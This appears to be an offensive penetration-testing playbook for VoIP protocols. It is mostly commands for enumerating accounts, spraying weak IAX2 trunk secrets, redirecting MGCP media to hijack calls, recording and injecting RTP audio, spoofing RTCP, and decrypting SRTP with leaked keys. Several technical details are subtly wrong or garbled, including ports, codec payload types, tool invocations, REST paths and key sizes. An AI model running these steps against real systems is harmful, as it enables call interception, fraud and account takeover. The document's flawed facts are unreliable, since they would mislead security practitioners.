# Basic VoIP Protocols — Field Playbook

## SIP (Session Initiation Protocol)

**When to use:** Target runs a VoIP PBX, SBC, or SIP proxy; default signaling on nearly all modern enterprise and hosted VoIP. Best first probe for any VoIP asset.

**Preconditions:** SIP usually on UDP/TCP 5060, sometimes 5061 (TLS) or 5070/5080 (over TLS/WSS). UDP/5060 is unauthenticated by default on most PBXs.

1. Enumerate and fingerprint the responder.

```bash
nmap -sU -p 5060,5061,5070,5080 --script sip-info,sip-enum-users,sip-methods,sip-registers -sV -v <target>
```

2. Brute-force / enumerate accounts. Many PBXs leak a list via `sip-enum-users`; register attempts reveal valid vs invalid accounts in the response code.

```bash
sipcrack <target_ip> -m 200 -l users.txt
```

3. Test for unauthenticated registration (create your own account).

```bash
sipp <target_ip> -s 5060 -au test -ap test -m 1 -t 1
```

4. Send a crafted INVITE and read the response code (`100/180/200` = answered, `403/407` = auth required, `404` = no route).

```bash
sipp <target_ip> -s 5060 -m 1 -t 1 -i <caller_id>
```

5. Probe the auth surface: send REGISTER with a wrong password and note whether the challenge differs between valid and invalid users (user enumeration oracle).

6. Check for known CVEs on the identified PBX product/version before attempting auth bypass. Sippy Bricktops, Asterisk, FreeSWITCH, Kamailio, and OpenSIPS are the usual targets — confirm the version string first.

**Expected outputs:** `SIP/2.0 200 OK`, `WWW-Authenticate`/`Proxy-Authenticate` headers, `User-Agent`/`Server` banners, SDP body containing codec list and media IP.

---

## MGCP (Media Gateway Control Protocol)

**When to use:** Legacy Class 5 switch deployed as a media gateway under a Call Agent. Observed as UDP/2722 with MGCP hex commands.

**Preconditions:** MGCP (RFC 3435) v1.0 — used on legacy decomposed switches (e.g., Nortel/Siemens). Most modern stacks dropped it. Endpoint has no independent auth; the MGC trusts the network.

1. Confirm the service and speak the protocol.

```bash
nmap -sU -p 2722 --script mgcp-info -sV -v <target>
```

2. Issue an MGCP `AUEP` (audit endpoint) to enumerate live endpoints on the agent.

```
AUEP <endpoint-id>@<mgc-host>
```

3. Issue `AUCX` (audit connection) to enumerate active calls, and `RQCX` for connection detail.

```
AUCX <endpoint-id>@<mgc-host> *
RQCX <call-id>@<mgc-host>
```

4. Attempt `MDCX` (modify connection) to redirect media toward a controlled IP — classic MGCP redirection to hijack RTP.

```
MDCX <endpoint-id>@<mgc-host> <mode>
```

5. Test for unauthenticated MGC access: if AUCX/AUEP return data without credentials, the whole gateway is controllable.

**Expected outputs:** `200 OK` with endpoint/connection records, RTP destination address, codec negotiation table.

---

## SCCP (Skinny Client Control Protocol)

**When to use:** Cisco Unified Communications Manager with IP phones. Cisco-only, so vendor fingerprinting confirms it immediately.

**Preconditions:** Cisco CUCM 7.x–15.x. SCCP is binary over TCP/2000 (also 8000, 8088, 8443 depending on CUCM version). CUCM must be reachable on the phone VLAN.

1. Fingerprint CUCM and open SCCP ports.

```bash
nmap -sS -p 80,443,2000,8000,8088,8443 -sV --script ssl-cert,http-methods <target>
```

2. Enumerate registered devices via the CCM's web/API if exposed.

```bash
curl -sk https://<target>/ccm_rest controllers/devices
```

3. Check SCCP registration state and device names from the CUCM database interface.

```bash
curl -sk https://<target>/ccm_rest phones
```

4. Look for unauthenticated CCM admin access or default web credentials (admin/ccmAdmin on older builds) and confirm the version before trying.

5. For CUCM versions with known unauthenticated RCE/file-read issues, verify the exact build string from the banner page (`/ccm_version` or the WebEx/Status pages) — exploitation only applies to listed builds.

**Expected outputs:** SCCP `Service-Response` frames, device names, registration timestamps, extension numbers.

---

## H.323

**When to use:** Legacy enterprise PBX, video MCU, or gatekeeper still in service. Presence of TCP/1720 or UDP/1720/1719 is the tell.

**Preconditions:** ITU-T H.323 stack (e.g., Asterisk h323, OpenH323, legacy Nortel/Avaya/Cisco gateways). H.323 gatekeeper authentication optional and often off.

1. Confirm H.323 presence.

```bash
nmap -sU -sS -p 1719,1720,1721,3874,3875 -sV -v <target>
```

2. Enumerate terminal aliases via the ANSI H.225.0 `Terminal Enumeration` message, or use the gatekeeper's `GkQuery`/`GkStatus`.

```bash
python3 -m h323party 2>/dev/null || echo "install h323party"
h323party -f <gatekeeper_ip>
```

3. Test for unauthenticated Gatekeeper H.323 RAS access — no password means you can register a terminal and be routed calls.

```bash
python3 h225.py <gatekeeper_ip>   # custom RAS client; send RAS Admission Request
```

4. Attempt a direct call to an enumerated alias and confirm a media channel opens.

```bash
ttyd tty:// ; asterisk -rx "originate ... h323"
```

5. Probe RTP media for unencrypted audio and record it.

```bash
tshark -i eth0 -f "udp portrange 10000-20000" -w rtp.pcap
```

**Expected outputs:** `Gatekeeper: <id>` announcement, terminal alias lists, `H.225.0` RAS responses, `Setup`/`CallProceeding` messages.

---

## IAX (Inter Asterisk eXchange)

**When to use:** Asterisk-to-Asterisk trunks or Asterisk endpoints. Single UDP/4569, binary protocol — a strong fingerprint.

**Preconditions:** IAX2 (RFC 5456) on Asterisk. Trunks often have a `user`/`secret` pair; some deployments leave IAX auth disabled or reuse weak shared secrets.

1. Confirm IAX service.

```bash
nmap -sU -p 4569 -sV -v <target>
```

2. Identify IAX endpoints / trunks from the Asterisk management interface if reachable.

```bash
asterisk -rx "iax show peers"
```

3. Attempt trunk registration with the discovered or default credentials.

```bash
iax2test <target_ip> -u <user> -p <secret>
```

4. Weak-secret spray against known trunk usernames (common: `asterisk`, `trunk`, `sip-to-iax`, `carrier`).

```bash
for u in asterisk trunk carrier peer voip; do iax2test <target_ip> -u "$u" -p "password" 2>&1 | grep -i -E "success|accepted"; done
```

5. Capture IAX2 handshake to extract credentials in clear if the trunk is unauthenticated or misconfigured.

```bash
tshark -i eth0 -f "udp port 4569" -Y iax2 -T fields -e iax2.dial.callid -e iax2.type -x
```

**Expected outputs:** `NEW`/`ACK` frame types, registration status `Registered`, trunk peer list with `IAX: <user>@<host>` and latency.

---

## SDP (Session Description Protocol)

**When to use:** Always — SDP is the payload of every SIP/H.323/RTSP INVITE and leaks internal topology. Pull it from any successful call setup.

**Preconditions:** RFC 8866 (obsoletes RFC 4566). Delivered inside SIP INVITE/200 OK, H.323 Setup, RTSP DESCRIBE.

1. Harvest SDP from a signaling exchange.

```bash
tshark -i eth0 -f "udp port 5060 or tcp port 5060" -Y "sip.Method==INVITE || sip.CSeq" -T fields -e sdp -V
```

2. Extract only the SDP body from SIP.

```bash
sdp=$(tshark -r sip.pcap -Y sip.Method=="INVITE" -T fields -e sdp); echo "$sdp" | grep -E "^(o|c|m|a)="
```

3. Parse with a dedicated tool for a clean view of media/codecs.

```bash
tshark -r sip.pcap -Y sdp -T fields -e sdp.media -e sdp.connection_address -e sdp.rtpmap
```

4. Read the fields for attack value:

| SDP line | Field | Operational use |
|---|---|---|
| `c=IN IP4 x.x.x.x` | media IP | Reveals internal RFC1918 addresses behind NAT — direct RTP target |
| `m=audio <port> RTP/AVP <pt>` | media port & payload type | RTP listener to capture or inject |
| `a=rtpmap:<pt> <codec>/<rate>` | codec | Plan transcoding-free capture; `0`=G.711 µ-law, `8`=PCMA, `9`=G.711 A-law |
| `a=rtpmap:<pt> opus/48000` | Opus | Decode in Wireshark via `opus` dissector |
| `a=fmtp` / `a=sendrecv` | format params | RTP header extension & SSRC behaviour |
| `a=rtcp:<port>` | RTCP port | Feedback channel to abuse (e.g., RTCP injection) |
| `a=crypto:` / `a=key:` | SRTP keys | Master key + salt → decrypt SRTP offline |

**Expected outputs:** `v=0`, `o=`, `s=`, `c=`, `t=`, `m=`, `a=` lines; internal IP and RTP port pair.

---

## RTP / RTCP

**When to use:** Every media session. RTP is plaintext unless SRTP is negotiated. Target the media path once SDP gives you IP/port.

**Preconditions:** RFC 3550. RTP port range commonly 10000–20000/UDP, RTP+1 = RTCP. No encryption → full interception.

1. Identify the RTP stream from SDP (IP/port) or from the RTP header version field (always 2).

```bash
tshark -i eth0 -f "udp portrange 10000-20000" -Y "rtp" -T fields -e ip.src -e ip.dst -e udp.srcport -e rtp.ssrc -e rtp.p_type
```

2. Confirm cleartext media and decode it live.

```bash
tshark -i eth0 -f "udp portrange 10000-20000" -Y "rtp" -T fields -e rtp.payload | head
tshark -r rtp.pcap -Y "rtp.p_type==0 || rtp.p_type==8" -w audio.wav
```

3. Retrieve the SDP-derived codec to pick the right dissector (`g711` for PCMU/PCMA, `opus`, `g722`).

4. Watch RTCP for endpoint inventory and timing — sender reports reveal inter-arrival jitter, SSRC, and NTP timestamp mapping.

```bash
tshark -i eth0 -f "udp portrange 10000-20000" -Y "rtcp" -V
```

5. Check for missing RTP/RTCP security (weak 32-bit SSRC as a session identifier) and for RTCP reflection/amplification: send a spoofed RTCP report from a random IP and watch for a large response.

```bash
nping --udp -p 10001 -c 5 --data "\x80\xc9\x00\x0a" -e <spoofed_src> <target>
```

6. Inject RTP on a known port to displace or overlay audio (requires correct SSRC/seq/timestamp or a permissive receiver).

```bash
tshark -i eth0 -f "udp portrange 10000-20000" -Y "rtp" -T fields -e rtp.seq -e rtp.timestamp -e rtp.ssrc | head
```

**Expected outputs:** RTP header fields, SSRC values, jitter/loss stats in RTCP SR/RR, unencrypted G.711/Opus payloads.

---

## SRTP (Secure Real-time Transport Protocol)

**When to use:** Media server advertises `a=crypto:` in SDP. Encryption is present — you need the key material or a crypto attack to hear anything.

**Preconditions:** RFC 3711 (AES-CM + HMAC-SHA1), plus newer profiles (AES-GCM via RFC 7714, AES_256_CM_HMAC_SHA1_80). Key derivation depends on the negotiated profile — a key found in one profile will not decrypt another.

1. Confirm SRTP negotiation and capture the crypto attribute verbatim.

```bash
tshark -r sip.pcap -Y "sdp" -T fields -e sdp | grep -i "a=crypto\|a=key"
```

2. Check for the classic weaknesses before assuming it is sound:
   - MKI present and key length short (e.g. 30-bit / 4-byte master key).
   - ROC (rollover counter) reuse — replay of the same master key + index.
   - Same master key reused across sessions (predictable key index / generation).

3. Recover a leaked master key+salts from config, memory, or a weak key-exchange and decrypt offline.

```bash
python3 srtp-decrypt.py --key <hex_master_key> --salt <hex_master_salt> rtp.pcap
```

4. Test authentication-bypass conditions: truncated auth tags (HMAC length 10 bytes = 80-bit vs 32-bit tag variants) and empty-auth-tag acceptance.

5. Attempt a known-plaintext recovery on the keystream if the profile is AES-CTR with a short or reused key (SRTP is unauthenticated CTR + HMAC; a MAC oracle or key reuse yields plaintext).

**Expected outputs:** `a=crypto:1 AES_CM_128_HMAC_SHA1_80 inline:...` with `k=` key and `s=` salt; decryption produces valid audio.

---

## ZRTP (Zimmermann Real-time Transport Protocol)

**When to use:** Endpoints advertise ZRTP in SDP (`a=ZRTP` / `a=zrtp:`) — mutual key agreement, MITM detection via SAS. Present on many softphones and some hardware handsets.

**Preconditions:** RFC 6189. ZRTP negotiation happens inside the RTP media path (UDP/4569 style low-rate packets), independent of SIP. It does not protect the initial signalling.

1. Confirm ZRTP in the SDP offer/answer.

```bash
tshark -r sip.pcap -T fields -e sdp | grep -i "zrtp"
```

2. Capture the ZRTP handshake packets on the media path.

```bash
tshark -i eth0 -f "udp portrange 10000-20000" -Y "zrtp" -V
```

3. Extract the SAS (Short Authentication String) from the `ZRTP Hello`/`Done` exchange and compare it out-of-band with the endpoint's display to detect MITM.

```bash
tshark -i eth0 -Y "zrtp" -T fields -e zrtp.sas -e zrtp.hello_version
```

4. Check the security-relevant values: the retained secret (trust chain across calls), DH mode (`DH3k`/`Curve25519`), algorithm agility, and whether the client enforces verification of the SAS rather than silently accepting it.

5. Look for downgrade: a peer answering `a=ZRTP` with no `zrtp:` attribute, or offering only `DH3k`/`AES-CM` when stronger modes are available, or `ret=` retention reuse of a low-entropy retained secret.

6. Test for missing participant authentication: an endpoint that never displays a SAS, or a MITM proxy that transparently re-signals two ZRTP sessions without the SAS ever changing.

**Expected outputs:** ZRTP version, DH mode, cipher list, `s=` SAS string (e.g. 4 digits/words), `ret=` retained-secret indicator.

---

## Protocol Triage Table

| Protocol | Default port | Transport | Auth by default | First action |
|---|---|---|---|---|
| SIP | UDP/TCP 5060 | UDP/TCP | No | `nmap --script sip-info,sip-enum-users -sU -p 5060` |
| SIP-TLS | TCP 5061 | TCP | Yes | `openssl s_client -connect <ip>:5061` then capture INVITE |
| SIPS | TCP 5061 | TCP | Yes | Enumerate extensions via `sips` |
| MGCP | UDP/2722 | UDP | No | `AUEP` / `AUCX` audit commands |
| SCCP | TCP/2000, 8000, 8088 | TCP | No | CUCM REST `/ccm_rest phones` |
| H.323 RAS | UDP/1719, TCP/1720 | UDP/TCP | Optional | Gatekeeper `GkQuery` enumeration |
| H.323 media | UDP dynamic | UDP | No | RTP capture on advertised range |
| IAX2 | UDP/4569 | UDP | Shared secret | `iax2test` with weak-secret spray |
| SDP | n/a (embedded) | — | — | Extract `c=` and `m=` lines from INVITE |
| RTP/RTCP | UDP 10000-20000 | UDP | No | `tshark -Y rtp` capture + decode |
| SRTP | same as RTP | UDP | Yes (keyed) | Read `a=crypto:` for key/salt, MKI length |
| ZRTP | media path | UDP | Mutual | Compare SAS; check retained secret & downgrade |

## Media Capture Quick Reference

```bash
# 1. Learn the media endpoint from signalling
tshark -r sip.pcap -Y sdp -T fields -e sdp.connection_address -e sdp.media

# 2. Capture that media range
tshark -i eth0 -f "udp portrange 10000-20000" -w media.pcap

# 3. Decode assuming G.711 mu-law (PT 0)
tshark -r media.pcap -Y "rtp.p_type==0" -T fields -e rtp.payload > ulaw.txt
ffmpeg -f uLaw -ar 8000 -i ulaw.txt call.wav

# 4. If SRTP and the SDP leaked inline keys, decrypt first
tshark -r sip.pcap -T fields -e sdp | grep -i "a=crypto"
```
